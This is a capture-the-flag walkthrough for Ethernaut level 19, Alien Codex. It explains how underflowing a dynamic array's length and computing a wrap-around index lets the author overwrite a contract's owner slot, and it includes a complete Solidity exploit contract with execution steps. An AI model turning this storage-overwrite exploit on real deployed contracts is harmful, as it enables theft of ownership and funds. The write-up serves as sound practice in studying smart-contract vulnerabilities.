# Ethernaut Level 19 — Alien Codex

## Objective

Take ownership of the `AlienCodex` challenge contract by overwriting the inherited `_owner` state variable.

The vulnerability comes from three things working together:

- `retract()` decreases the dynamic array length without checking whether it is already zero.
- Solidity `0.5.0` does not check unsigned integer underflow by default.
- `revise()` writes to a dynamic-array element, and its storage location can be made to wrap around to slot `0`.

## 1. The contracts

The challenge inherits from `Ownable`:

```solidity
contract Ownable {
    address private _owner;

    constructor() internal {
        _owner = msg.sender;
    }

    function owner() public view returns (address) {
        return _owner;
    }

    // Other ownership functions...
}

contract AlienCodex is Ownable {
    bool public contact;
    bytes32[] public codex;

    modifier contacted() {
        assert(contact);
        _;
    }

    function makeContact() public {
        contact = true;
    }

    function record(bytes32 _content) public contacted {
        codex.push(_content);
    }

    function retract() public contacted {
        codex.length--;
    }

    function revise(uint256 i, bytes32 _content)
        public
        contacted
    {
        codex[i] = _content;
    }
}
```

The goal is to change `_owner` to the address that calls the exploit function.

## 2. Work out the storage layout first

Solidity lays out inherited state variables before the child contract's state variables. It also packs smaller variables into a slot when they fit.

A storage slot is 32 bytes.

- `_owner` is an `address`, so it uses 20 bytes.
- `contact` is a `bool`, so it uses 1 byte.
- Together they use 21 bytes, so they fit in the same slot.
- `codex` is a dynamic array. Its assigned slot stores the array length.

The relevant layout is:

| Storage slot | Contents |
|---|---|
| `0` | `_owner` (20 bytes) and `contact` (1 byte) |
| `1` | `codex.length` |

The unused 11 bytes in slot `0` do not change this layout.

**The target is slot `0`, because `_owner` is stored there.**

A write to the entire 32-byte slot will overwrite both `_owner` and `contact`. That is fine: `revise()` checks `contact` before performing the write.

## 3. Where the array elements are stored

The dynamic array's assigned storage slot is `1`, but its elements do not start in slot `1`.

For a dynamic array whose slot is `s`, Solidity stores the elements starting at:

```text
keccak256(s)
```

For `codex`, `s = 1`. Define:

```text
p = keccak256(1)
```

The storage location of an element is therefore:

```text
codex[index] → p + index
```

The addition is performed using 256-bit EVM storage-slot arithmetic. Values wrap around modulo `2^256`.

For example:

```text
codex[0] → p
codex[1] → p + 1
codex[2] → p + 2
```

The exploit chooses an index that makes `p + index` wrap around to slot `0`.

## 4. Make the array length underflow

Initially, the array is empty:

```text
codex.length = 0
```

The vulnerable function is:

```solidity
function retract() public contacted {
    codex.length--;
}
```

Calling it while the array is empty performs:

```text
0 - 1
```

In Solidity `0.5.0`, unsigned integer arithmetic is unchecked by default. A `uint256` wraps around modulo `2^256`, so:

```text
0 - 1 = 2^256 - 1
```

After `retract()`:

```text
codex.length = 2^256 - 1
```

This is the maximum value a `uint256` can hold.

That enormous length matters because `revise()` checks that the supplied index is within the array's length.

## 5. Calculate the index that points to slot zero

The array element storage formula is:

```text
storage location = p + index
```

We want the result to be slot `0`:

```text
p + index = 0
```

Since storage-slot arithmetic wraps around at `2^256`, we can make the sum equal `2^256`:

```text
p + index = 2^256
```

Rearrange:

```text
index = 2^256 - p
```

A `uint256` can hold values only up to `2^256 - 1`. The expression can be written using that maximum value:

```text
index = (2^256 - 1) - p + 1
```

The `+ 1` is necessary because the maximum `uint256` value is one less than `2^256`.

### Small 8-bit example

An unsigned 8-bit integer has 256 possible values: `0` through `255`. Arithmetic wraps modulo `256`.

Suppose `p = 200`. To make the sum wrap to zero:

```text
200 + index = 256
index = 256 - 200
index = 56
```

Then:

```text
200 + 56 = 256 → 0
```

The same idea applies to `uint256`, except the wraparound boundary is `2^256`.

### Solidity calculation

The array's storage slot is `1`, so calculate `p` and the index like this:

```solidity
uint256 p = uint256(keccak256(abi.encode(uint256(1))));
uint256 i = (2**256 - 1) - p + 1;
```

The result is equivalent to:

```text
i = 2^256 - p
```

And therefore:

```text
p + i = 2^256 → 0
```

So `codex[i]` maps to storage slot `0`.

## 6. Why the index passes the bounds check

`revise()` accesses:

```solidity
codex[i] = _content;
```

Solidity checks that the index is less than the array length.

After the underflow:

```text
codex.length = 2^256 - 1
```

Our index is:

```text
i = 2^256 - p
```

Because `p` is a Keccak-256 hash value and is greater than `1`:

```text
2^256 - p < 2^256 - 1
```

Therefore:

```text
i < codex.length
```

The bounds check passes. The storage-location calculation then wraps around to slot `0`.

## 7. Put my address into the storage slot

The `revise()` function accepts a `bytes32` value:

```solidity
function revise(uint256 i, bytes32 _content)
    public
    contacted
{
    codex[i] = _content;
}
```

To write my address in the correct format, use:

```solidity
bytes32(uint256(uint160(msg.sender)))
```

The conversions work as follows:

1. `msg.sender` is the address calling the exploit function.
2. `uint160(msg.sender)` converts the 20-byte address to a 160-bit integer.
3. `uint256(...)` widens it to 256 bits, adding zeroes in the higher-order bytes.
4. `bytes32(...)` converts the 256-bit value to the type expected by `revise()`.

The resulting 32-byte value has:

```text
Higher 12 bytes: zero
Lower 20 bytes:  caller's address
```

An address is stored in the lower 20 bytes of its storage slot. Writing this value to slot `0` therefore sets `_owner` to the caller's address.

It also clears the packed `contact` byte. This does not stop the current call: `revise()` checks the `contacted` modifier before executing its body, and the storage write happens afterward.

## 8. Exploit contract

Deploy this contract with the address of the Ethernaut `AlienCodex` instance:

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.5.0;

contract AlienCodex {
    function makeContact() public;
    function retract() public;
    function revise(uint256 i, bytes32 _content) public;
}

contract ExploitAlienCodex {
    AlienCodex alienCodex;

    constructor(address _addr) public {
        alienCodex = AlienCodex(_addr);
    }

    function Exploit() public {
        // 1. Satisfy the contacted modifier.
        alienCodex.makeContact();

        // 2. Underflow codex.length from 0 to 2^256 - 1.
        alienCodex.retract();

        // 3. Calculate the start of codex's element storage.
        //    codex is assigned storage slot 1.
        uint256 p = uint256(
            keccak256(abi.encode(uint256(1)))
        );

        // 4. Find the index whose element storage location wraps to slot 0.
        uint256 i = (2**256 - 1) - p + 1;

        // 5. Write the caller's address into slot 0.
        alienCodex.revise(
            i,
            bytes32(uint256(uint160(msg.sender)))
        );
    }
}
```

The interface in this example declares only the three functions the exploit calls. The deployed target is still the original Ethernaut contract, which also inherits from `Ownable`.

## 9. Execute the exploit

1. Copy the address of the Ethernaut `AlienCodex` instance.
2. Deploy `ExploitAlienCodex`, passing that instance address to its constructor.
3. Call `Exploit()` from the player account whose address should become the owner.
4. Check the target contract's owner.

The exploit runs in one transaction:

```text
Exploit()
   |
   +--> makeContact()
   |       contact = true
   |
   +--> retract()
   |       codex.length: 0 → 2^256 - 1
   |
   +--> calculate p = keccak256(1)
   |
   +--> calculate i = 2^256 - p
   |
   +--> revise(i, caller's address)
           |
           +--> codex[i] maps to storage slot 0
           |
           +--> _owner is overwritten
```

Check the result with:

```javascript
await contract.owner()
```

It should return the address that called `Exploit()`.

## 10. Key points to remember

### Storage layout

```text
Slot 0: _owner (20 bytes) + contact (1 byte)
Slot 1: codex.length
```

### Dynamic array element location

```text
element location = keccak256(array slot) + index
```

For `codex`:

```text
p = keccak256(1)
codex[index] → p + index
```

### Underflow

In Solidity `0.5.0`:

```text
0 - 1 = 2^256 - 1
```

### Index calculation

We need the element location to wrap to zero:

```text
p + index = 0
```

Using wraparound arithmetic:

```text
index = 2^256 - p
      = (2^256 - 1) - p + 1
```

### Final write

```solidity
alienCodex.revise(
    i,
    bytes32(uint256(uint160(msg.sender)))
);
```

This makes `codex[i]` write to slot `0`, overwriting `_owner`.

## Conclusion

The ownership takeover is possible because `retract()` allows the length of an empty dynamic array to underflow. The resulting maximum array length lets `revise()` accept a carefully calculated index.

The element location is calculated as:

```text
keccak256(1) + index
```

Choosing:

```text
index = 2^256 - keccak256(1)
```

makes the storage location wrap around to slot `0`. Since slot `0` contains `_owner`, writing the caller's address there takes ownership of the contract.

**Level 19 — Completed**
